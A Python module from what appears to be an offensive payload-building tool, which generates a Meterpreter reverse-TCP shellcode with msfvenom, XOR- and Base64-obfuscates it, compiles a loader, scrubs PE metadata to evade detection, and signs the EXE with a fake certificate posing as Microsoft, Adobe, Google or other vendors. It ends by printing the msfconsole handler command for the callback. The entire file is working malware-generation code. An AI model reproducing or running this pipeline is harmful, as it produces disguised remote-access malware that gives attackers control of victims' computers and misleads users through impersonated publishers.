# utils/generator.py
import subprocess
import os
import random
import uuid
import time
import base64
import shutil
import json

import lief

import config


# ─── Certificate catalogue ────────────────────────────────────────────────────

CERTIFICATES = {
    "microsoft": {"name": "Microsoft Corporation",         "url": "https://www.microsoft.com", "exe": "office.exe"},
    "adobe":     {"name": "Adobe Systems Incorporated",    "url": "https://www.adobe.com",     "exe": "adobe.exe"},
    "apple":     {"name": "Apple Inc.",                    "url": "https://www.apple.com",     "exe": "apple.exe"},
    "oracle":    {"name": "Oracle Corporation",            "url": "https://www.oracle.com",    "exe": "oracle.exe"},
    "google":    {"name": "Google LLC",                    "url": "https://www.google.com",    "exe": "chrome.exe"},
    "mozilla":   {"name": "Mozilla Corporation",           "url": "https://www.mozilla.org",   "exe": "firefox.exe"},
    "intel":     {"name": "Intel Corporation",             "url": "https://www.intel.com",     "exe": "intel.exe"},
    "ibm":       {"name": "IBM Corporation",               "url": "https://www.ibm.com",       "exe": "ibm.exe"},
}


def get_certificate(cert_name: str | None) -> dict:
    """Return cert dict for *cert_name*, falling back to a random one."""
    if cert_name and cert_name in CERTIFICATES:
        return {"id": cert_name, "value": CERTIFICATES[cert_name]}
    key = random.choice(list(CERTIFICATES))
    return {"id": key, "value": CERTIFICATES[key]}


# ─── PE modifier (kept self-contained) ───────────────────────────────────────

def _modify_pe(input_path: str, output_path: str) -> None:
    MEM_READ             = 0x40000000
    MEM_WRITE            = 0x80000000
    MEM_EXECUTE          = 0x20000000
    CNT_CODE             = 0x00000020
    CNT_INITIALIZED_DATA = 0x00000040

    binary = lief.parse(input_path)
    if binary is None:
        raise RuntimeError(f"LIEF failed to parse PE: {input_path}")

    binary.header.time_date_stamps = int(time.time()) - random.randint(1_000_000, 10_000_000)

    if binary.has_debug:
        binary.remove_debug()
    if binary.has_rich_header:
        binary.rich_header = None

    for section in binary.sections:
        if section.name not in (".text", ".rdata", ".idata"):
            section.name = ".data1"

        if section.has_characteristic(MEM_EXECUTE):
            section.characteristics = MEM_READ | MEM_EXECUTE | CNT_CODE
        else:
            section.characteristics = MEM_READ | MEM_WRITE | CNT_INITIALIZED_DATA

        if section.size > 0x100:
            section.size += (0x10 - (section.size % 0x10))

    builder = lief.PE.Builder(binary)
    builder.build()
    builder.write(output_path)


# ─── Main entry point ─────────────────────────────────────────────────────────

def generate_payload(loader_name: str, cert_name: str, xor_key: int | None = None) -> str:
    """
    Build a fully-obfuscated, fake-signed Windows EXE payload.

    All intermediate files live inside  <project>/outputs/workdir/<job_id>/
    so nothing is written to /tmp or any other system directory.

    Returns the absolute path to the finished EXE inside
    <project>/outputs/generated_payloads/.
    """
    # ── validate inputs ───────────────────────────────────────────────────────
    if loader_name not in config.LOADERS:
        raise ValueError(f"Unknown loader '{loader_name}'. Valid: {config.LOADERS}")

    certificate = get_certificate(cert_name)
    XOR_KEY = xor_key if xor_key is not None else random.randint(1, 254)
    HEX_KEY = f"{XOR_KEY:02x}"

    # ── per-job working directory (no /tmp) ───────────────────────────────────
    job_id  = uuid.uuid4().hex[:8]
    job_dir = os.path.join(config.WORKDIR, job_id)
    os.makedirs(job_dir, exist_ok=True)

    # ── file names (all inside job_dir) ───────────────────────────────────────
    shellcode_raw  = os.path.join(job_dir, "sc.raw")
    header_file    = os.path.join(job_dir, "shellcode_encoded.h")
    loader_src     = os.path.join(job_dir, "payload.cpp")
    temp_exe       = os.path.join(job_dir, "temp_payload.exe")
    key_pem        = os.path.join(job_dir, "key.pem")
    cert_pem       = os.path.join(job_dir, "cert.pem")
    pfx_file       = os.path.join(job_dir, f"{certificate['id']}.pfx")

    final_name = f"payload_{loader_name}_{certificate['id']}_{HEX_KEY}_{job_id}.exe"
    final_path = os.path.join(config.GENERATED_DIR, final_name)

    print(f"[+] Job {job_id} | loader={loader_name} | cert={certificate['id']} | xor=0x{HEX_KEY}")

    try:
        # 1. Generate raw shellcode ────────────────────────────────────────────
        print("[+] Generating raw shellcode with msfvenom...")
        subprocess.run(
            [
                "msfvenom", "-p", "windows/x64/meterpreter/reverse_tcp",
                f"LHOST={config.LHOST}", f"LPORT={config.LPORT}",
                "EXITFUNC=thread", "-f", "raw", "-o", shellcode_raw,
            ],
            check=True,
            cwd=job_dir,
        )

        # 2. XOR + Base64 encode ───────────────────────────────────────────────
        print("[+] Encoding shellcode...")
        with open(shellcode_raw, "rb") as f:
            sc = f.read()

        xor_encoded = bytes([b ^ XOR_KEY for b in sc])
        b64_encoded = base64.b64encode(xor_encoded).decode()

        # 3. Write C header ────────────────────────────────────────────────────
        with open(header_file, "w") as f:
            f.write("#pragma once\n")
            f.write('const char *b64_shellcode =\n')
            for i in range(0, len(b64_encoded), 80):
                f.write(f' "{b64_encoded[i:i+80]}"\n')
            f.write(";\n")
            f.write(f"const unsigned char XOR_KEY = 0x{HEX_KEY};\n")

        # 4. Copy loader source ────────────────────────────────────────────────
        src_loader = os.path.join(config.LOADERS_DIR, f"{loader_name}.cpp")
        if not os.path.exists(src_loader):
            raise FileNotFoundError(f"Loader not found: {src_loader}")
        shutil.copy(src_loader, loader_src)

        # 5. Compile with MinGW ────────────────────────────────────────────────
        print("[+] Compiling with MinGW...")
        subprocess.run(
            [
                "x86_64-w64-mingw32-g++", "payload.cpp", "-o", "temp_payload.exe",
                "-lcrypt32", "-s", "-static",
                "-Wl,--nxcompat", "-Wl,--dynamicbase", "-Wl,--high-entropy-va",
                "-O2", "-fno-strict-aliasing", "-w", "-lurlmon",
            ],
            check=True,
            cwd=job_dir,
        )

        # 6. Modify PE with LIEF ───────────────────────────────────────────────
        print("[+] Modifying PE metadata...")
        _modify_pe(temp_exe, temp_exe)

        # 7. Generate fake self-signed certificate ────────────────────────────
        print("[+] Generating fake certificate...")
        subprocess.run(
            [
                "openssl", "req", "-x509", "-newkey", "rsa:2048",
                "-keyout", key_pem, "-out", cert_pem,
                "-days", "365", "-nodes",
                "-subj", f"/CN={certificate['value']['name']}",
            ],
            check=True,
            cwd=job_dir,
        )

        # 8. Bundle into PFX ───────────────────────────────────────────────────
        print("[+] Creating PFX bundle...")
        subprocess.run(
            [
                "openssl", "pkcs12", "-export",
                "-out", pfx_file, "-inkey", key_pem, "-in", cert_pem,
                "-passout", "pass:123456",
            ],
            check=True,
            cwd=job_dir,
        )

        # 9. Sign executable ───────────────────────────────────────────────────
        print("[+] Signing executable with osslsigncode...")
        subprocess.run(
            [
                "osslsigncode", "sign",
                "-pkcs12", pfx_file, "-pass", "123456",
                "-n",  certificate["value"]["exe"],
                "-i",  certificate["value"]["url"],
                "-in",  temp_exe,
                "-out", final_path,
            ],
            check=True,
            cwd=job_dir,
        )

        if not os.path.exists(final_path):
            raise RuntimeError("Signed EXE was not produced")

        print(f"[+] Payload ready: {final_path}")
        print(
            f"[!] Handler: msfconsole -qx 'use exploit/multi/handler; "
            f"set PAYLOAD windows/x64/meterpreter/reverse_tcp; "
            f"set LHOST={config.LHOST}; set LPORT={config.LPORT}; run'"
        )
        return final_path

    except subprocess.CalledProcessError as e:
        print(f"[-] Subprocess error: {e}")
        raise

    finally:
        # Clean up the per-job work directory
        shutil.rmtree(job_dir, ignore_errors=True)
